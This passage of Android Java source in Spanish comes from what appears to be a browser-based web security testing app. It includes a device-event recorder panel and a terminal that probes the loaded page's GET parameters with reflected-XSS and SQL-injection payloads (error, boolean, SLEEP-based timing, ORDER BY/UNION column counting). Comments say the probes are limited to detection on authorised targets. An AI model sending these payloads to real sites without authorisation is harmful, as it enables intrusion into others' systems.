        addPanelButton("Permitir acceso a uso (Ajustes)", v -> { try { startActivity(new Intent(Settings.ACTION_USAGE_ACCESS_SETTINGS)); } catch (Exception e) { Toast.makeText(this, "No se pudo abrir Ajustes", Toast.LENGTH_SHORT).show(); } });
        addPanelButton("Activar escucha de notificaciones (Ajustes)", v -> { try { startActivity(new Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS)); } catch (Exception e) { Toast.makeText(this, "No se pudo abrir Ajustes", Toast.LENGTH_SHORT).show(); } });

        deviceModuleCard(DeviceRegistryManager.MODULE_SENSORS, "Sensores y ubicación", "GPS (latitud, longitud, precisión), acelerómetro, giroscopio, luz y proximidad, con registro por tiempo.");
        deviceModuleCard(DeviceRegistryManager.MODULE_BATTERY, "Batería y eventos", "Nivel y carga en el tiempo, pantalla on/off, bloqueo/desbloqueo, arranque, USB/cargador conectado.");
        deviceModuleCard(DeviceRegistryManager.MODULE_NETWORK, "Red en el tiempo", "Escaneos WiFi periódicos (SSID, señal y canal, sin BSSID), Bluetooth cercano y señal celular.");
        deviceModuleCard(DeviceRegistryManager.MODULE_NOTIFICATIONS, "Notificaciones", "Qué notificaciones llegan (solo paquete y hora; nunca título ni texto). Requiere activar la escucha en Ajustes.");
        deviceModuleCard(DeviceRegistryManager.MODULE_APP_USAGE, "Uso de apps · primer y segundo plano", "App en primer plano, transiciones a segundo plano y tiempo de uso. Requiere acceso a uso.");
        deviceModuleCard(DeviceRegistryManager.MODULE_SYSTEM, "Sistema", "CPU, memoria y temperatura en el tiempo, apps instaladas y sus permisos.");
        deviceModuleCard(DeviceRegistryManager.MODULE_APPS, "Apps y paquetes", "Lanzamientos, instalación, actualización, desinstalación y cambios de permisos.");
        addPanelButton("Instantánea de permisos ahora", v -> snapshotPermissionsNow());
        addPanelButton("Exportar apps instaladas (CSV)", v -> exportInstalledAppsCsv());
        deviceModuleCard(DeviceRegistryManager.MODULE_BROADCASTS, "Broadcasts del sistema", "Arranque, pantalla on/off, bloqueo/desbloqueo, batería, cargador, USB, modo avión, cambio de hora/zona y de red.");
        deviceModuleCard(DeviceRegistryManager.MODULE_SETTINGS, "Ajustes", "Brillo, volumen, modo avión, WiFi/datos on/off, cuando cambian.");
        deviceModuleCard(DeviceRegistryManager.MODULE_FILES, "Archivos y contenido", "Cambios en MediaStore (nombre y hora) y en la carpeta externa propia. Nunca se lee el contenido de los archivos.");
        deviceModuleCard(DeviceRegistryManager.MODULE_APP_NETWORK, "Red por app", "Datos usados por app (RX/TX) y cambios de conexión. Requiere acceso a uso.");

        // Auditoría propia: cada acción dentro del registrador queda en la
        // misma línea de tiempo, con hash encadenado verificable.
        addPanelText("Auditoría propia", Color.WHITE);
        addPanelText("Cada acción dentro del registrador (iniciar, detener, exportar, borrar) queda registrada con fecha, hora y resultado, en una sola línea de tiempo con hash encadenado SHA-256.", Color.LTGRAY);
        if (deviceChainStatus != null) addPanelText(deviceChainStatus, deviceChainStatus.contains("ÍNTEGRA") ? Color.rgb(105, 205, 150) : Color.rgb(255, 120, 120));
        addPanelButton("Verificar cadena de hash", v -> {
            boolean ok = false;
            try { ok = deviceManager().verifyChain(); } catch (Exception ignored) { }
            deviceChainStatus = ok ? "Cadena verificada: ÍNTEGRA" : "Cadena verificada: ROTA (hay eventos alterados o corruptos)";
            deviceAudit("verificar_cadena", ok ? "íntegra" : "rota");
            renderNow();
        });
        addPanelButton("Exportar todo (CSV)", v -> { deviceShareText("BrowserDebug · registro del dispositivo (csv)", deviceManager().exportCsv(null)); deviceAudit("exportar", "csv completo"); });
        addPanelButton("Exportar todo (JSON)", v -> { deviceShareText("BrowserDebug · registro del dispositivo (json)", deviceManager().exportJson(null)); deviceAudit("exportar", "json completo"); });
        addPanelButton("Borrar todo el registro", v -> {
            new AlertDialog.Builder(this)
                .setTitle("Borrar registro del dispositivo")
                .setMessage("Se borran todos los eventos de todos los módulos. La propia acción de borrado queda auditada como un evento nuevo.")
                .setPositiveButton("Borrar", (d, w) -> {
                    int n = 0;
                    try { n = deviceManager().clearAll(); } catch (Exception ignored) { }
                    deviceAudit("borrar_todo", n + " eventos eliminados");
                    Toast.makeText(this, n + " eventos eliminados", Toast.LENGTH_SHORT).show();
                    renderNow();
                })
                .setNegativeButton("Cancelar", null)
                .show();
        });
        // Actualización en vivo mientras la pestaña está visible (cada 5 s).
        if (panelContent != null) panelContent.postDelayed(() -> { if ("DISPOSITIVO".equals(activePanel)) requestRender(); }, 5000);
    }

    private void termRunDevice() {
        try {
            List<DeviceEventStore.Event> last = deviceManager().recent(null, 10);
            termPrint("$ dispositivo · " + deviceManager().count(null) + " evento(s) · grabando: " + (DeviceRecorderService.isRunning() ? "SÍ" : "no"), NEON_BLUE);
            if (last.isEmpty()) termPrint("  sin eventos todavía", Color.LTGRAY);
            for (DeviceEventStore.Event e : last) termPrint("  " + deviceEventLine(e), Color.rgb(215, 220, 230));
        } catch (Exception e) {
            termPrint("$ dispositivo · error: " + e.getMessage(), Color.rgb(255, 120, 120));
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == DEVICE_PERM_REQUEST) {
            int granted = 0;
            for (int r : grantResults) if (r == PackageManager.PERMISSION_GRANTED) granted++;
            Toast.makeText(this, "Permisos del registro: " + granted + "/" + grantResults.length + " concedidos", Toast.LENGTH_SHORT).show();
            renderNow();
        }
    }

    // ---------- Terminal de ejecución (v3.2) ----------
    private void termPrint(String text, int color) {
        synchronized (terminalLines) {
            terminalLines.add(text);
            terminalColors.add(color);
            while (terminalLines.size() > 200) { terminalLines.remove(0); terminalColors.remove(0); }
        }
        runOnUiThread(() -> {
            if (terminalView != null) {
                terminalView.append(text + "\n");
                if (panelScroll != null) panelScroll.post(() -> panelScroll.fullScroll(View.FOCUS_DOWN));
            } else if (activePanel.equals("TERMINAL")) renderNow();
        });
    }

    private void showTerminalPanel() {
        addPanelText("Terminal · ejecución", NEON_BLUE_HEADING);
        addPanelText("Cada envío de la app deja aquí su línea: tecnologías, cabeceras, WAF, Intruso (fuzzing), sondeos del escaneo y pruebas de parámetros. «Ejecutar secuencia» los corre todos seguidos sobre la página actual.", Color.LTGRAY);
        addPanelButton(terminalRunning ? "Ejecutando secuencia…" : "▶ Ejecutar secuencia", v -> runTerminalSequence());
        addPanelButton(sqliDetectRunning ? "Detener SQLi" : "SQLi: solo detección", v -> { if (sqliDetectRunning) sqliDetectRunning = false; else runSqliDetection(); });
        // v3.5: comprobación segura de FZZ también desde la Terminal.
        addPanelButton(fzzSafeRunning ? "Detener FZZ" : "FZZ: comprobación segura", v -> { if (fzzSafeRunning) fzzSafeRunning = false; else runFzzSafeCheck(); });
        addPanelText("Ejecución automática por apartado", Color.WHITE);
        addPanelText("Cada botón corre la acción automática de ese apartado y deja el resultado en esta terminal.", Color.LTGRAY);
        addPanelButton("Consola · volcar errores recientes", v -> termDumpConsole());
        addPanelButton("Solicitudes · volcar peticiones recientes", v -> termDumpNetwork());
        addPanelButton("Repetidor · enviar petición actual", v -> sendRepeaterRequest());
        addPanelButton("OWASP · escaneo automático completo", v -> startScan());
        addPanelButton(autoScanOnLoad ? "● Auto-escanear al cargar: ACTIVADO" : "○ Auto-escanear al cargar: desactivado", v -> { autoScanOnLoad = !autoScanOnLoad; if (autoScanOnLoad) lastAutoScanUrl = null; savePanelPrefs(); termPrint("$ auto-xss al cargar " + (autoScanOnLoad ? "ACTIVADO (canario aleatorio por escaneo)" : "desactivado"), autoScanOnLoad ? Color.rgb(105, 205, 150) : Color.LTGRAY); renderNow(); });
        addPanelButton(autoXssRunning ? "Detener auto-XSS" : "OWASP · auto-XSS (canario aleatorio)", v -> { if (autoXssRunning) stopAutoXssScan(); else startAutoXssScan(false); });
        if (autoXssStatus != null) addPanelText(autoXssStatus, Color.WHITE);
        addPanelButton(paramMinerRunning ? "Detener Param Miner" : "Param Miner · descubrir parámetros ocultos", v -> { if (paramMinerRunning) stopParamMiner(); else startParamMiner(); });
        if (paramMinerStatus != null) addPanelText(paramMinerStatus, Color.WHITE);
        addPanelButton("JS y bundles · analizar y generar payloads", v -> termRunJs());
        addPanelButton("Recon · DNS, mapa y tecnologías", v -> termRunRecon());
        addPanelButton("VPN · comprobar estado del túnel", v -> termCheckVpn());
        addPanelButton("Reporte · generar y resumir", v -> termRunReport());
        addPanelButton("Dispositivo · volcar eventos recientes", v -> termRunDevice());
        addPanelButton("Limpiar terminal", v -> { synchronized (terminalLines) { terminalLines.clear(); terminalColors.clear(); } if (terminalView != null) terminalView.setText(""); renderNow(); });
        // v3.8 (solo DEBUG): forzar un crash nativo para probar el lector
        // de tombstones. SIGSEGV (11) mata el proceso al instante; al
        // relanzar, el colector de onCreate guarda el tombstone y se ve en
        // Reporte → Tombstones. No existe en release.
        if (BuildConfig.DEBUG) {
            addPanelButton("Forzar crash nativo (prueba)", v -> {
                Toast.makeText(this, "Crash nativo en 1 s: al relanzar, revisa Reporte → Tombstones", Toast.LENGTH_LONG).show();
                uiHandler.postDelayed(() -> android.os.Process.sendSignal(android.os.Process.myPid(), 11), 1000);
            });
        }
        terminalView = new android.widget.TextView(this);
        terminalView.setTypeface(android.graphics.Typeface.MONOSPACE);
        terminalView.setTextSize(12);
        terminalView.setTextColor(Color.rgb(215, 220, 230));
        terminalView.setBackgroundColor(Color.rgb(5, 8, 13));
        terminalView.setPadding(dp(8), dp(8), dp(8), dp(8));
        android.text.SpannableStringBuilder sb = new android.text.SpannableStringBuilder();
        synchronized (terminalLines) {
            if (terminalLines.isEmpty()) {
                sb.append("$ browserdebug --terminal\nToca «Ejecutar secuencia» para correr tecnologías, cabeceras, WAF y pruebas de parámetros sobre la página actual.");
            } else {
                for (int i = 0; i < terminalLines.size(); i++) {
                    int start = sb.length();
                    sb.append(terminalLines.get(i)).append("\n");
                    sb.setSpan(new android.text.style.ForegroundColorSpan(terminalColors.get(i)), start, sb.length(), android.text.Spanned.SPAN_EXCLUSIVE_EXCLUSIVE);
                }
            }
        }
        terminalView.setText(sb);
        panelContent.addView(terminalView, new LinearLayout.LayoutParams(-1, -2));
        if (panelScroll != null) panelScroll.post(() -> panelScroll.fullScroll(View.FOCUS_DOWN));
    }

    private void runTerminalSequence() {
        String url = webView.getUrl();
        if (url == null) { Toast.makeText(this, "Carga una página primero", Toast.LENGTH_SHORT).show(); return; }
        if (terminalRunning) return;
        terminalRunning = true;
        final String target = url;
        final String ua = webView.getSettings().getUserAgentString();
        termPrint("$ secuencia " + shortUrl(target), NEON_BLUE);
        renderNow();
        new Thread(() -> {
            runOnUiThread(() -> detectTech());
            waitTerminalFlag(0);
            runOnUiThread(() -> analyzeHeaders());
            waitTerminalFlag(1);
            runOnUiThread(() -> testWaf());
            waitTerminalFlag(2);
            testParamsTerminal(target, ua);
            runOnUiThread(() -> {
                terminalRunning = false;
                termPrint("$ secuencia terminada", Color.rgb(105, 205, 150));
                if (activePanel.equals("TERMINAL")) renderNow();
            });
        }).start();
    }

    private void waitTerminalFlag(int which) {
        long deadline = System.currentTimeMillis() + 30000;
        while (System.currentTimeMillis() < deadline) {
            try { Thread.sleep(300); } catch (InterruptedException ignored) { return; }
            boolean done;
            switch (which) {
                case 0: done = !techAnalyzing; break;
                case 1: done = !cspAnalyzing; break;
                case 2: done = !wafChecking; break;
                case 3: done = !dnsResolving; break;
                case 4: done = !crawlRunning; break;
                default: done = !tlsChecking; break;
            }
            if (done) return;
        }
    }

    // Pruebas de parámetros (v3.2): para cada parámetro GET de la URL
    // actual envía el canario, un XSS y un SQLi y registra si se refleja
    // o si aparece un error de base de datos. Se ejecuta en la terminal.
    private void testParamsTerminal(String baseUrl, String ua) {
        java.util.Set<String> names = Uri.parse(baseUrl).getQueryParameterNames();
        if (names == null || names.isEmpty()) {
            termPrint("→ sin parámetros GET en la URL actual", Color.LTGRAY);
            return;
        }
        String token = canaryToken == null || canaryToken.trim().isEmpty() ? "testxss9988" : canaryToken.trim();
        int tested = 0;
        for (String name : names) {
            if (tested >= 6) break;
            tested++;
            final String fName = name;
            termPrint("$ param «" + name + "»", NEON_BLUE);
            String[] r1 = directProbe(urlWithParam(baseUrl, name, token), ua);
            if (r1 != null && (r1[1].contains(token) || r1[1].contains(Uri.encode(token)))) {
                termPrint("  canario REFLEJADO en «" + name + "» (HTTP " + r1[0] + ")", Color.rgb(255, 205, 100));
                // v3.3 (B): reflejo del canario es INFO (el token es
                // alfanumérico y no prueba falta de codificación).
                final String fText1 = "[INFO] Parámetro «" + fName + "» refleja el canario (terminal) · HTTP " + r1[0] + " · fragmento: " + snippetAround(r1[1], token);
                final String fKey1 = "terminal|canary|" + fName;
                runOnUiThread(() -> addScanFindingKeyed(fKey1, fText1));
            } else termPrint("  canario: sin reflejo en «" + name + "»" + (r1 == null ? " (sin respuesta)" : " (HTTP " + r1[0] + ")"), Color.rgb(215, 220, 230));
            String xss = "<img src=x onerror=alert(document.domain)>";
            String[] r2 = directProbe(urlWithParam(baseUrl, name, xss), ua);
            if (r2 != null && r2[1].contains(xss)) {
                termPrint("  XSS REFLEJADO en «" + name + "» (HTTP " + r2[0] + ")", Color.rgb(255, 120, 120));
                // v3.3 (B): payload con < > intactos en el cuerpo es
                // MEDIO; sin ejecución confirmada no es ALTO.
                final String fText2 = "[MEDIO] Parámetro «" + fName + "» refleja XSS sin codificar (terminal) · HTTP " + r2[0] + " · fragmento: " + snippetAround(r2[1], xss);
                final String fKey2 = "terminal|xss|" + fName;
                runOnUiThread(() -> addScanFindingKeyed(fKey2, fText2));
            } else if (r2 != null && r2[1].contains(Uri.encode(xss))) {
                termPrint("  XSS reflejado codificado en «" + name + "» (HTTP " + r2[0] + ")", Color.rgb(215, 220, 230));
                final String fText2b = "[INFO] Parámetro «" + fName + "» refleja XSS solo codificado (terminal) · HTTP " + r2[0];
                final String fKey2b = "terminal|xss-enc|" + fName;
                runOnUiThread(() -> addScanFindingKeyed(fKey2b, fText2b));
            } else termPrint("  XSS: sin reflejo en «" + name + "»" + (r2 == null ? " (sin respuesta)" : " (HTTP " + r2[0] + ")"), Color.rgb(215, 220, 230));
            String[] r3 = directProbe(urlWithParam(baseUrl, name, "' OR '1'='1"), ua);
            if (r3 != null && containsSqlError(r3[1].toLowerCase(java.util.Locale.ROOT))) {
                termPrint("  SQLi: ERROR SQL en «" + name + "» (HTTP " + r3[0] + ")", Color.rgb(255, 120, 120));
                // v3.3 (B): error de base de datos es evidencia, no
                // confirmación de explotación: MEDIO, no ALTO.
                final String fText3 = "[MEDIO] Posible SQLi en «" + fName + "» (terminal, error de base de datos) · HTTP " + r3[0];
                final String fKey3 = "terminal|sqli|" + fName;
                runOnUiThread(() -> addScanFindingKeyed(fKey3, fText3));
            } else termPrint("  SQLi: sin error en «" + name + "»" + (r3 == null ? " (sin respuesta)" : " (HTTP " + r3[0] + ")"), Color.rgb(215, 220, 230));
            try { Thread.sleep(300); } catch (InterruptedException ignored) { }
        }
    }

    // v3.4: detección SQLi, SOLO DETECCIÓN. Reimplementación en Java
    // de los conceptos del script de Manuel (línea base, error,
    // booleano verdadero/falso, una prueba de tiempo, conteo de
    // columnas). Lo que NO se integra, bajo ningún concepto:
    // - extracción: sin GROUP_CONCAT, information_schema, sqlite_master,
    //   pg_tables/sysobjects, sin bases/tablas/columnas/datos, sin
    //   búsqueda binaria carácter por carácter, sin SLEEP en bucle.
    // - bypass WAF para extraer: sin técnicas de evasión en cascada,
    //   sin tampers, sin comentarios /**/ para evadir.
    // - integración sqlmap: sin subprocess, sin --risk/--level, sin
    //   modo stealth/anti-forense.
    // Límites: máx. 6 parámetros GET, 1 intento por técnica y
    // parámetro, vigilante de 12 s por paso (timeouts 5 s/7 s por
    // petición), botón de detener. Nunca [ALTO]: la detección sola es
    // como mucho [MEDIO] y pide confirmación manual.
    private static final String[] SQLI_ERROR_SIGNS = {"sql", "mysql", "syntax", "oracle", "postgresql", "sqlite", "warning", "error in"};

    private boolean sqliErrorSign(String lowerBody) {
        for (String s : SQLI_ERROR_SIGNS) if (lowerBody.contains(s)) return true;
        return false;
    }

    // Fragmento alrededor de la primera señal de error SQL, para el
    // hallazgo. Busca en minúsculas pero recorta del cuerpo original.
    private String sqliErrorFragment(String body) {
        if (body == null) return "";
        String lower = body.toLowerCase(java.util.Locale.ROOT);
        for (String s : SQLI_ERROR_SIGNS) {
            int i = lower.indexOf(s);
            if (i >= 0) return snippetAround(body, body.substring(i, Math.min(body.length(), i + s.length())));
        }
        return "";
    }

    // Petición GET directa con tiempo: devuelve {código, cuerpo, ms}
    // o null sin respuesta. Como directProbe pero con cookies de sesión
    // y midiendo el tiempo (lo necesita la prueba por tiempo).
    private String[] directProbeTimed(String urlStr, String ua, String cookies) {
        java.net.HttpURLConnection conn = null;
        long start = System.currentTimeMillis();
        try {
            conn = (java.net.HttpURLConnection) new java.net.URL(urlStr).openConnection();
            conn.setConnectTimeout(5000);
            conn.setReadTimeout(7000);
            conn.setRequestProperty("User-Agent", ua);
            if (cookies != null && !cookies.isEmpty()) conn.setRequestProperty("Cookie", cookies);
            conn.setInstanceFollowRedirects(true);
            int code = conn.getResponseCode();
            java.io.InputStream in;
            try { in = conn.getInputStream(); } catch (Exception e) { in = conn.getErrorStream(); }
            String body = "";
            if (in != null) {
                java.io.ByteArrayOutputStream buf = new java.io.ByteArrayOutputStream();
                byte[] chunk = new byte[8192];
                int read, total = 0;
                while ((read = in.read(chunk)) != -1 && total < 32 * 1024) { buf.write(chunk, 0, read); total += read; }
                in.close();
                body = new String(buf.toByteArray(), java.nio.charset.StandardCharsets.UTF_8);
            }
            return new String[]{String.valueOf(code), body, String.valueOf(System.currentTimeMillis() - start)};
        } catch (Exception ignored) {
            return null;
        } finally {
            if (conn != null) conn.disconnect();
        }
    }

    private void runSqliDetection() {
        String url = webView.getUrl();
        if (url == null) { Toast.makeText(this, "Carga una página primero", Toast.LENGTH_SHORT).show(); return; }
        if (sqliDetectRunning) return;
        sqliDetectRunning = true;
        final String target = url;
        // v3.2/v3.3: User-Agent y cookies se capturan en el hilo
        // principal antes de cualquier petición en segundo plano.
        final String ua = webView.getSettings().getUserAgentString();
        final String cookies = android.webkit.CookieManager.getInstance().getCookie(target);
        final String targetShort = shortUrl(target);
        termPrint("$ sqli solo-deteccion → " + targetShort, NEON_BLUE);
        termPrint("! Solo en objetivos autorizados. Detección sin extracción: no se sacan bases, tablas, columnas ni datos.", Color.rgb(255, 205, 100));
        renderNow();
        new Thread(() -> {
            java.util.Set<String> names = Uri.parse(target).getQueryParameterNames();
            if (names == null || names.isEmpty()) {
                termPrint("→ sin parámetros GET en la URL actual", Color.LTGRAY);
            } else {
                int tested = 0;
                for (String name : names) {
                    if (!sqliDetectRunning) break;
                    if (tested >= 6) break;
                    tested++;
                    final String fName = name;
                    termPrint("$ sqli «" + name + "» → " + targetShort, NEON_BLUE);
                    String normUrl = normalizeScanUrl(target);
                    // 1. Línea base.
                    String[] base = directProbeTimed(urlWithParam(target, name, "1"), ua, cookies);
                    if (base == null) { termPrint("  base: sin respuesta", Color.rgb(215, 220, 230)); continue; }
                    int baseCode = Integer.parseInt(base[0]);
                    int baseLen = base[1].length();
                    long baseMs = Long.parseLong(base[2]);
                    termPrint("  base: HTTP " + baseCode + " · " + baseLen + " B · " + baseMs + " ms", Color.rgb(215, 220, 230));
                    boolean baseHasError = sqliErrorSign(base[1].toLowerCase(java.util.Locale.ROOT));
                    // 2. Detección por error: una comilla. Solo cuenta si
                    // la señal de error NO estaba ya en la línea base.
                    if (sqliDetectRunning) {
                        String[] r = directProbeTimed(urlWithParam(target, name, "'"), ua, cookies);
                        if (r != null && sqliErrorSign(r[1].toLowerCase(java.util.Locale.ROOT)) && !baseHasError) {
                            termPrint("  error: ERROR SQL en «" + name + "» (HTTP " + r[0] + ")", Color.rgb(255, 120, 120));
                            final String fText = "[MEDIO] Posible SQLi en «" + fName + "» (detección por error) · " + targetShort + " · HTTP " + r[0] + " · fragmento: " + sqliErrorFragment(r[1]);
                            final String fKey = "sqli|error|" + normUrl + "|" + fName;
                            runOnUiThread(() -> addScanFindingKeyed(fKey, fText));
                        } else termPrint("  error: sin error SQL en «" + name + "»" + (r == null ? " (sin respuesta)" : " (HTTP " + r[0] + ")"), Color.rgb(215, 220, 230));
                    }
                    // 3. Detección booleana: UNA pareja verdadero/falso.
                    if (sqliDetectRunning) {
                        String[] rt = directProbeTimed(urlWithParam(target, name, "1' AND '1'='1"), ua, cookies);
                        String[] rf = directProbeTimed(urlWithParam(target, name, "1' AND '1'='2"), ua, cookies);
                        if (rt != null && rf != null) {
                            int tol = Math.max(10, baseLen / 50);
                            boolean trueNearBase = Math.abs(rt[1].length() - baseLen) <= tol;
                            boolean falseDiffers = Math.abs(rf[1].length() - rt[1].length()) > tol || !rf[0].equals(rt[0]);
                            if (trueNearBase && falseDiffers) {
                                termPrint("  booleano: verdadero ≈ base, falso difiere en «" + name + "»", Color.rgb(255, 205, 100));
                                final String fText = "[MEDIO] Posible SQLi booleana en «" + fName + "» (verdadero ≈ base, falso difiere; requiere confirmación manual) · " + targetShort + " · HTTP " + rt[0] + "/" + rf[0];
                                final String fKey = "sqli|bool|" + normUrl + "|" + fName;
                                runOnUiThread(() -> addScanFindingKeyed(fKey, fText));
                            } else termPrint("  booleano: sin diferencia consistente en «" + name + "»", Color.rgb(215, 220, 230));
                        } else termPrint("  booleano: sin respuesta en «" + name + "»", Color.rgb(215, 220, 230));
                    }
                    // 4. Detección por tiempo: UN solo intento, SLEEP 3 s.
                    if (sqliDetectRunning) {
                        String[] r = directProbeTimed(urlWithParam(target, name, "1' AND SLEEP(3)-- "), ua, cookies);
                        if (r != null) {
                            long ms = Long.parseLong(r[2]);
                            if (ms > baseMs + 2000 && ms >= 2500) {
                                termPrint("  tiempo: " + ms + " ms frente a base " + baseMs + " ms en «" + name + "»", Color.rgb(255, 205, 100));
                                final String fText = "[MEDIO] Posible SQLi por tiempo en «" + fName + "» (" + ms + " ms frente a base " + baseMs + " ms; requiere confirmación manual) · " + targetShort + " · HTTP " + r[0];
                                final String fKey = "sqli|time|" + normUrl + "|" + fName;
                                runOnUiThread(() -> addScanFindingKeyed(fKey, fText));
                            } else termPrint("  tiempo: sin retraso en «" + name + "» (" + ms + " ms)", Color.rgb(215, 220, 230));
                        } else termPrint("  tiempo: sin respuesta en «" + name + "»", Color.rgb(215, 220, 230));
                    }
                    // 5. Conteo de columnas: ORDER BY incremental y UNION
                    // SELECT NULL de 1 a 5 columnas como máximo. Solo
                    // dice si UNION es posible; no extrae nombres.
                    if (sqliDetectRunning) {
                        int orderCols = 0;
                        for (int n = 1; n <= 5 && sqliDetectRunning; n++) {
                            String[] r = directProbeTimed(urlWithParam(target, name, "1' ORDER BY " + n + "-- "), ua, cookies);
                            if (r == null) break;
                            if (containsSqlError(r[1].toLowerCase(java.util.Locale.ROOT)) || !r[0].equals(String.valueOf(baseCode))) break;
                            orderCols = n;
                        }
                        int unionCols = 0;
                        for (int n = 1; n <= 5 && sqliDetectRunning; n++) {
                            StringBuilder nulls = new StringBuilder();
                            for (int i = 0; i < n; i++) { if (i > 0) nulls.append(","); nulls.append("NULL"); }
                            String[] r = directProbeTimed(urlWithParam(target, name, "' UNION SELECT " + nulls + "-- "), ua, cookies);
                            if (r == null) break;
                            if (r[0].equals("200") && !containsSqlError(r[1].toLowerCase(java.util.Locale.ROOT))) { unionCols = n; break; }
                        }
                        if (unionCols > 0) {
                            termPrint("  columnas: UNION posible con " + unionCols + " columna(s) en «" + name + "»", Color.rgb(255, 205, 100));
                            final String fText = "[INFO] UNION posible con " + unionCols + " columna(s) en «" + fName + "» (conteo, sin extraer nombres) · " + targetShort;
                            final String fKey = "sqli|union|" + normUrl + "|" + fName;
                            runOnUiThread(() -> addScanFindingKeyed(fKey, fText));
                        } else if (orderCols > 0) {
                            termPrint("  columnas: ORDER BY acepta hasta " + orderCols + " en «" + name + "», sin UNION", Color.rgb(215, 220, 230));
                            final String fText = "[INFO] ORDER BY acepta hasta " + orderCols + " columna(s) en «" + fName + "» (conteo, sin UNION ni extracción) · " + targetShort;
                            final String fKey = "sqli|orderby|" + normUrl + "|" + fName;
                            runOnUiThread(() -> addScanFindingKeyed(fKey, fText));
                        } else termPrint("  columnas: sin UNION ni ORDER BY en «" + name + "»", Color.rgb(215, 220, 230));
                    }
                    try { Thread.sleep(300); } catch (InterruptedException ignored) { }
                }
            }
            sqliDetectRunning = false;
            runOnUiThread(() -> {
                termPrint("$ sqli terminado", Color.rgb(105, 205, 150));
                if (activePanel.equals("TERMINAL") || activePanel.equals("OWASP")) renderNow();
            });
        }).start();
    }

    // v3.5: ideas de FZZ reimplementadas en Java. NO se copia código
    // Python de FZZ: solo recon acotado, auto-parámetros, safe-checks
    // no destructivos, firmas base contra falsos positivos, reporte
    // con confianza y SAST conservador sobre bundles. Todo son
    // indicadores que requieren revisión manual; nunca prueba de
    // explotación. Solo en objetivos autorizados.
    private java.util.HashSet<String> fzzFindingKeys = new java.util.HashSet<>();
    private static final String[] FZZ_SENSITIVE_MARKERS = {"you have an error in your sql syntax", "warning: mysql", "mysql_fetch", "ora-", "postgresql", "sqlite3", "stack trace", "uncaught exception"};
    private static final String[][] FZZ_SAST_RULES = {
        {"innerHTML", "innerHTML", "media", "Asignación a innerHTML: si los datos vienen de la entrada sin sanear, puede ser XSS"},
        {"document.write", "document.write", "media", "document.write: escritura directa en el documento"},
        {"eval", "eval(", "media", "eval(): ejecución de cadenas como código"},
        {"Function", "Function(", "media", "new Function(): ejecución de cadenas como código"},
        {".src", ".src =", "baja", "Asignación a .src: revisa si el valor viene de la entrada"},
        {"location.href", "location.href", "baja", "location.href: posible redirección con datos de entrada"},
        {"href", "href =", "baja", "Asignación a href: revisa si el valor viene de la entrada"},
    };

    private int fzzConfidenceCount(String conf) {
        int n = 0;
        for (String f : fzzFindings) if (f.contains("confianza " + conf)) n++;
        return n;
    }

    private void fzzPause() {
        try { Thread.sleep(500); } catch (InterruptedException ignored) { }
    }

    // Añade un indicador FZZ deduplicado por clave: también entra en
    // la lista de hallazgos del escaneo con la regla v3.3 (nunca ALTO
    // por un indicador solo; la severidad la fija quien llama).
    private void fzzAddFinding(String key, String severity, String code, String conf, String detail) {
        if (fzzFindingKeys.contains(key)) return;
        fzzFindingKeys.add(key);
        String text = severity + " " + code + " · confianza " + conf + " · " + detail;
        fzzFindings.add(text);
        addScanFindingKeyed("fzz|" + key, text);
    }

    private String fzzExtractTitle(String body) {
        if (body == null) return "(sin título)";
        java.util.regex.Matcher m = java.util.regex.Pattern.compile("<title[^>]*>(.*?)</title>", java.util.regex.Pattern.CASE_INSENSITIVE | java.util.regex.Pattern.DOTALL).matcher(body);
        if (!m.find()) return "(sin título)";
        String t = m.group(1).replaceAll("<[^>]*>", "").trim();
        if (t.isEmpty()) return "(sin título)";
        return t.length() > 120 ? t.substring(0, 120) : t;
    }

    // Petición GET directa con timeout de 10 s y cuerpo capado a 32 KB:
    // devuelve {código, cuerpo, ms} o null sin respuesta.
    private String[] fzzProbeTimed(String urlStr, String ua, String cookies) {
        java.net.HttpURLConnection conn = null;
        long start = System.currentTimeMillis();
        try {
            conn = (java.net.HttpURLConnection) new java.net.URL(urlStr).openConnection();
            conn.setConnectTimeout(10000);
            conn.setReadTimeout(10000);
            conn.setRequestProperty("User-Agent", ua);
            if (cookies != null && !cookies.isEmpty()) conn.setRequestProperty("Cookie", cookies);
            conn.setInstanceFollowRedirects(true);
            int code = conn.getResponseCode();
            java.io.InputStream in;
            try { in = conn.getInputStream(); } catch (Exception e) { in = conn.getErrorStream(); }
            String body = "";
            if (in != null) {
                java.io.ByteArrayOutputStream buf = new java.io.ByteArrayOutputStream();
                byte[] chunk = new byte[8192];
                int read, total = 0;
                while ((read = in.read(chunk)) != -1 && total < 32 * 1024) { buf.write(chunk, 0, read); total += read; }
                in.close();
                body = new String(buf.toByteArray(), java.nio.charset.StandardCharsets.UTF_8);
            }
            return new String[]{String.valueOf(code), body, String.valueOf(System.currentTimeMillis() - start)};
        } catch (Exception ignored) {
            return null;
        } finally {
            if (conn != null) conn.disconnect();
        }
    }

    // Recon de FZZ: UNA sola GET con redirecciones. Devuelve
    // {código, URL final, tipo, tamaño B, ms, Server, X-Powered-By,
    // Allow, título, cuerpo} con el cuerpo capado a 512 KB. Rellena
    // el perfil y las firmas base (marcadores que ya estaban en la
    // respuesta base, para no reportarlos como hallazgo después).
    private String[] fzzFetchRecon(String urlStr, String ua, String cookies) {
        java.net.HttpURLConnection conn = null;
        long start = System.currentTimeMillis();
        try {
            conn = (java.net.HttpURLConnection) new java.net.URL(urlStr).openConnection();
            conn.setConnectTimeout(10000);
            conn.setReadTimeout(10000);
            conn.setRequestProperty("User-Agent", ua);
            if (cookies != null && !cookies.isEmpty()) conn.setRequestProperty("Cookie", cookies);
            conn.setInstanceFollowRedirects(true);
            int code = conn.getResponseCode();
            String finalUrl = conn.getURL() == null ? urlStr : conn.getURL().toString();
            String ctype = conn.getContentType() == null ? "(sin tipo)" : conn.getContentType();
            String server = conn.getHeaderField("Server");
            String powered = conn.getHeaderField("X-Powered-By");
            String allow = conn.getHeaderField("Allow");
            java.io.InputStream in;
            try { in = conn.getInputStream(); } catch (Exception e) { in = conn.getErrorStream(); }
            String body = "";
            if (in != null) {
                java.io.ByteArrayOutputStream buf = new java.io.ByteArrayOutputStream();
                byte[] chunk = new byte[8192];
                int read, total = 0;
                while ((read = in.read(chunk)) != -1 && total < 512 * 1024) { buf.write(chunk, 0, read); total += read; }
                in.close();
                body = new String(buf.toByteArray(), java.nio.charset.StandardCharsets.UTF_8);
            }
